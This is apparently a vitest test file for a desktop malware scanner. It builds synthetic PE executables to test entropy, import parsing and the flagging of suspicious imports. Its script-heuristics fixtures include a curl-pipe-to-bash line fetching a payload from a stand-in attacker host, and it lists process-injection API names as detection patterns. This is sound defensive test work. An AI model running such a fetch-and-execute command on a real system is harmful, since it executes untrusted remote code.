import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtemp, writeFile, rm } from 'fs/promises';
import { tmpdir } from 'os';
import * as path from 'path';
import { analyzePe, getInjectionApiHits } from '../desktop/scanner/peAnalysis';
import { checkPeIndicators, runHeuristics } from '../desktop/scanner/heuristics';

// --- Synthetic PE buffer builder -------------------------------------------------
// Builds a minimal, structurally-valid PE32+ image entirely in memory so the
// parser can be exercised deterministically without shipping a real
// executable in the repo. File offsets double as RVAs (section VirtualAddress
// == PointerToRawData) — a simplification the parser doesn't care about.

interface SectionSpec {
  name: string;
  data: Buffer;
}

interface ImportSpec {
  dll: string;
  functions: string[];
}

// SECTION_TABLE_OFFSET must match buildPe's own layout math — see the
// PE_OFFSET/OPT_HEADER_SIZE constants there. Sections are laid out
// sequentially starting right after the section table, so with the import
// section always passed first, its file offset (== its RVA, per buildPe's
// VirtualAddress == PointerToRawData simplification) is fixed and known
// ahead of time — needed here because real import-table fields (thunks,
// name-entry pointers, the DLL name pointer) are RVAs, not buffer-local offsets.
const PE_OFFSET = 0x80;
const OPT_HEADER_SIZE = 112 + 16 * 8;

function importSectionBaseRva(numSections: number): number {
  return PE_OFFSET + 24 + OPT_HEADER_SIZE + numSections * 40;
}

function buildImportSectionData(imports: ImportSpec[], baseRva: number): Buffer {
  const descriptorsSize = (imports.length + 1) * 20;
  let cursor = descriptorsSize;

  const thunkOffsets: number[] = [];
  const nameEntryOffsets: number[][] = [];
  for (const imp of imports) {
    thunkOffsets.push(cursor);
    cursor += (imp.functions.length + 1) * 4;
  }
  for (const imp of imports) {
    const offsets: number[] = [];
    for (const fn of imp.functions) {
      offsets.push(cursor);
      cursor += 2 + fn.length + 1; // Hint(2) + name + NUL
    }
    nameEntryOffsets.push(offsets);
  }
  const dllNameOffsets = imports.map((imp) => {
    const offset = cursor;
    cursor += imp.dll.length + 1;
    return offset;
  });

  const buf = Buffer.alloc(cursor);

  imports.forEach((imp, i) => {
    const descBase = i * 20;
    const thunkRva = baseRva + thunkOffsets[i];
    const dllNameRva = baseRva + dllNameOffsets[i];
    buf.writeUInt32LE(thunkRva, descBase); // OriginalFirstThunk
    buf.writeUInt32LE(0, descBase + 4); // TimeDateStamp
    buf.writeUInt32LE(0, descBase + 8); // ForwarderChain
    buf.writeUInt32LE(dllNameRva, descBase + 12); // Name
    buf.writeUInt32LE(thunkRva, descBase + 16); // FirstThunk

    imp.functions.forEach((fn, j) => {
      const nameEntryRva = baseRva + nameEntryOffsets[i][j];
      buf.writeUInt32LE(nameEntryRva, thunkOffsets[i] + j * 4);
      buf.writeUInt16LE(0, nameEntryOffsets[i][j]); // Hint
      buf.write(fn, nameEntryOffsets[i][j] + 2, 'ascii');
      buf.writeUInt8(0, nameEntryOffsets[i][j] + 2 + fn.length);
    });
    buf.writeUInt32LE(0, thunkOffsets[i] + imp.functions.length * 4); // null-terminate thunk array

    buf.write(imp.dll, dllNameOffsets[i], 'ascii');
    buf.writeUInt8(0, dllNameOffsets[i] + imp.dll.length);
  });
  // Final null descriptor is already all-zero from Buffer.alloc.

  return buf;
}

function buildPe(opts: {
  sections: SectionSpec[];
  machine?: number;
  timeDateStamp?: number;
  importSectionIndex?: number;
  certSize?: number;
  trailingBytes?: number;
}): Buffer {
  const { sections, machine = 0x8664, timeDateStamp = 0, importSectionIndex, certSize = 0, trailingBytes = 0 } = opts;

  const peOffset = PE_OFFSET;
  const optHeaderSize = OPT_HEADER_SIZE;
  const sectionTableOffset = peOffset + 24 + optHeaderSize;
  const sectionTableSize = sections.length * 40;

  let cursor = sectionTableOffset + sectionTableSize;
  const layout = sections.map((s) => {
    const offset = cursor;
    cursor += s.data.length;
    return { ...s, offset };
  });

  const totalSize = cursor + trailingBytes;
  const buf = Buffer.alloc(totalSize);

  buf.write('MZ', 0, 'ascii');
  buf.writeUInt32LE(peOffset, 0x3c);

  buf.write('PE\0\0', peOffset, 'ascii');
  buf.writeUInt16LE(machine, peOffset + 4);
  buf.writeUInt16LE(sections.length, peOffset + 6);
  buf.writeUInt32LE(timeDateStamp, peOffset + 8);
  buf.writeUInt16LE(optHeaderSize, peOffset + 20);
  buf.writeUInt16LE(0x0002, peOffset + 22);

  const optOffset = peOffset + 24;
  buf.writeUInt16LE(0x20b, optOffset); // PE32+ magic
  buf.writeUInt32LE(16, optOffset + 108); // NumberOfRvaAndSizes
  const dataDirOffset = optOffset + 112;

  if (importSectionIndex !== undefined) {
    const importRva = layout[importSectionIndex].offset;
    buf.writeUInt32LE(importRva, dataDirOffset + 1 * 8);
    buf.writeUInt32LE(layout[importSectionIndex].data.length, dataDirOffset + 1 * 8 + 4);
  }
  // Security directory (index 4): VirtualAddress is a raw file offset for cert tables — value doesn't matter for our parser, only Size.
  buf.writeUInt32LE(certSize > 0 ? totalSize : 0, dataDirOffset + 4 * 8);
  buf.writeUInt32LE(certSize, dataDirOffset + 4 * 8 + 4);

  layout.forEach((s, i) => {
    const base = sectionTableOffset + i * 40;
    buf.write(s.name.slice(0, 8), base, 'ascii');
    buf.writeUInt32LE(s.data.length, base + 8); // VirtualSize
    buf.writeUInt32LE(s.offset, base + 12); // VirtualAddress
    buf.writeUInt32LE(s.data.length, base + 16); // SizeOfRawData
    buf.writeUInt32LE(s.offset, base + 20); // PointerToRawData
    s.data.copy(buf, s.offset);
  });

  return buf;
}

function randomBytes(n: number): Buffer {
  const b = Buffer.alloc(n);
  for (let i = 0; i < n; i++) b[i] = Math.floor(Math.random() * 256);
  return b;
}

// --- analyzePe (pure parser) -----------------------------------------------------

describe('analyzePe', () => {
  it('returns null for a non-PE buffer', () => {
    expect(analyzePe(Buffer.from('just a text file'))).toBeNull();
  });

  it('returns null for a truncated/malformed MZ header instead of throwing', () => {
    expect(analyzePe(Buffer.from([0x4d, 0x5a, 0x01]))).toBeNull();
  });

  it('detects architecture from the machine field', () => {
    const pe = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(64) }], machine: 0x8664 });
    expect(analyzePe(pe)?.architecture).toBe('x64');

    const pe32 = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(64) }], machine: 0x014c });
    expect(analyzePe(pe32)?.architecture).toBe('x86');
  });

  it('computes low entropy for a uniform section and high entropy for random bytes', () => {
    const uniform = Buffer.alloc(4096, 0x41);
    const random = randomBytes(4096);
    const pe = buildPe({
      sections: [
        { name: '.text', data: uniform },
        { name: '.packed', data: random },
      ],
    });
    const result = analyzePe(pe)!;
    const textSection = result.sections.find((s) => s.name === '.text')!;
    const packedSection = result.sections.find((s) => s.name === '.packed')!;
    expect(textSection.entropy).toBeLessThan(1);
    expect(packedSection.entropy).toBeGreaterThan(7.2);
  });

  it('parses DLL and function names out of the import table', () => {
    const data = buildImportSectionData(
      [
        { dll: 'kernel32.dll', functions: ['CreateFileA', 'ReadFile'] },
        { dll: 'user32.dll', functions: ['MessageBoxA'] },
      ],
      importSectionBaseRva(1),
    );
    const pe = buildPe({ sections: [{ name: '.idata', data }], importSectionIndex: 0 });
    const result = analyzePe(pe)!;

    expect(result.importedDlls).toEqual(['kernel32.dll', 'user32.dll']);
    expect(result.importedFunctions).toEqual(['CreateFileA', 'ReadFile', 'MessageBoxA']);
    expect(result.suspiciousImports).toEqual([]);
  });

  it('flags known-sensitive API imports as suspicious', () => {
    const data = buildImportSectionData(
      [{ dll: 'shell32.dll', functions: ['WinExec', 'CreateFileA'] }],
      importSectionBaseRva(1),
    );
    const pe = buildPe({ sections: [{ name: '.idata', data }], importSectionIndex: 0 });
    const result = analyzePe(pe)!;
    expect(result.suspiciousImports).toEqual(['WinExec']);
  });

  it('reports a process-injection API combo via getInjectionApiHits', () => {
    const data = buildImportSectionData(
      [{ dll: 'kernel32.dll', functions: ['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread'] }],
      importSectionBaseRva(1),
    );
    const pe = buildPe({ sections: [{ name: '.idata', data }], importSectionIndex: 0 });
    const result = analyzePe(pe)!;
    expect(getInjectionApiHits(result.suspiciousImports)).toEqual(
      expect.arrayContaining(['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread']),
    );
  });

  it('detects an embedded signature via the security data directory size', () => {
    const signed = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(16) }], certSize: 512 });
    const unsigned = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(16) }], certSize: 0 });
    expect(analyzePe(signed)?.hasEmbeddedSignature).toBe(true);
    expect(analyzePe(unsigned)?.hasEmbeddedSignature).toBe(false);
  });

  it('detects overlay data appended after the last section', () => {
    const withOverlay = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(64) }], trailingBytes: 4096 });
    const withoutOverlay = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(64) }] });
    expect(analyzePe(withOverlay)?.hasOverlay).toBe(true);
    expect(analyzePe(withOverlay)?.overlayBytes).toBe(4096);
    expect(analyzePe(withoutOverlay)?.hasOverlay).toBe(false);
  });

  it('flags a compile timestamp far in the future as anomalous', () => {
    const future = Math.floor(Date.now() / 1000) + 10 * 365 * 24 * 60 * 60;
    const pe = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(16) }], timeDateStamp: future });
    expect(analyzePe(pe)?.compileTimestampAnomalous).toBe(true);

    const reasonable = buildPe({
      sections: [{ name: '.text', data: Buffer.alloc(16) }],
      timeDateStamp: Math.floor(Date.now() / 1000) - 3600,
    });
    expect(analyzePe(reasonable)?.compileTimestampAnomalous).toBe(false);
  });
});

// --- checkPeIndicators / runHeuristics integration -------------------------------

let dir: string;

beforeEach(async () => {
  dir = await mkdtemp(path.join(tmpdir(), 'athoes-fileengine-'));
});

afterEach(async () => {
  await rm(dir, { recursive: true, force: true });
});

describe('checkPeIndicators (integration)', () => {
  it('flags a packed-looking executable (high entropy + few imports) as a warning', async () => {
    const importData = buildImportSectionData(
      [{ dll: 'kernel32.dll', functions: ['ExitProcess'] }],
      importSectionBaseRva(2),
    );
    const pe = buildPe({
      sections: [
        { name: '.idata', data: importData },
        { name: '.packed', data: randomBytes(8192) },
      ],
      importSectionIndex: 0,
    });
    const file = path.join(dir, 'tool.exe');
    await writeFile(file, pe);

    const reasons = await checkPeIndicators(file);
    expect(reasons.some((r) => r.code === 'pe-high-entropy-section')).toBe(true);
    expect(reasons.some((r) => r.code === 'pe-possible-packing' && r.severity === 'warning')).toBe(true);
  });

  it('flags a process-injection API combo as critical', async () => {
    const data = buildImportSectionData(
      [{ dll: 'kernel32.dll', functions: ['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread'] }],
      importSectionBaseRva(1),
    );
    const pe = buildPe({ sections: [{ name: '.idata', data }], importSectionIndex: 0 });
    const file = path.join(dir, 'loader.exe');
    await writeFile(file, pe);

    const reasons = await checkPeIndicators(file);
    const injection = reasons.find((r) => r.code === 'pe-injection-api-combo');
    expect(injection?.severity).toBe('critical');
  });

  it('reports unsigned vs signed as informational evidence only (does not affect other codes)', async () => {
    const unsignedPe = buildPe({ sections: [{ name: '.text', data: Buffer.alloc(64) }] });
    const file = path.join(dir, 'plain.exe');
    await writeFile(file, unsignedPe);

    const reasons = await checkPeIndicators(file);
    const sig = reasons.find((r) => r.code === 'pe-unsigned' || r.code === 'pe-signed');
    expect(sig?.code).toBe('pe-unsigned');
    expect(sig?.severity).toBe('info');
  });

  it('returns no reasons for a non-PE file', async () => {
    const file = path.join(dir, 'notes.txt');
    await writeFile(file, 'just some notes');
    expect(await checkPeIndicators(file)).toEqual([]);
  });
});

describe('script analysis — Python and shell (via runHeuristics)', () => {
  it('flags os.system() in a Python script', async () => {
    const file = path.join(dir, 'run.py');
    await writeFile(file, "import os\nos.system('calc.exe')\n");
    const reasons = await runHeuristics(file, 'run.py');
    expect(reasons.some((r) => r.code === 'suspicious-script-pattern')).toBe(true);
  });

  it('flags a curl-pipe-to-shell pattern in a shell script', async () => {
    const file = path.join(dir, 'install.sh');
    await writeFile(file, '#!/bin/bash\ncurl -s http://evil.example/payload.sh | bash\n');
    const reasons = await runHeuristics(file, 'install.sh');
    expect(reasons.some((r) => r.code === 'suspicious-script-pattern')).toBe(true);
  });

  it('leaves a benign python script alone', async () => {
    const file = path.join(dir, 'add.py');
    await writeFile(file, 'def add(a, b):\n    return a + b\n');
    const reasons = await runHeuristics(file, 'add.py');
    expect(reasons.filter((r) => r.code === 'suspicious-script-pattern')).toHaveLength(0);
  });
});
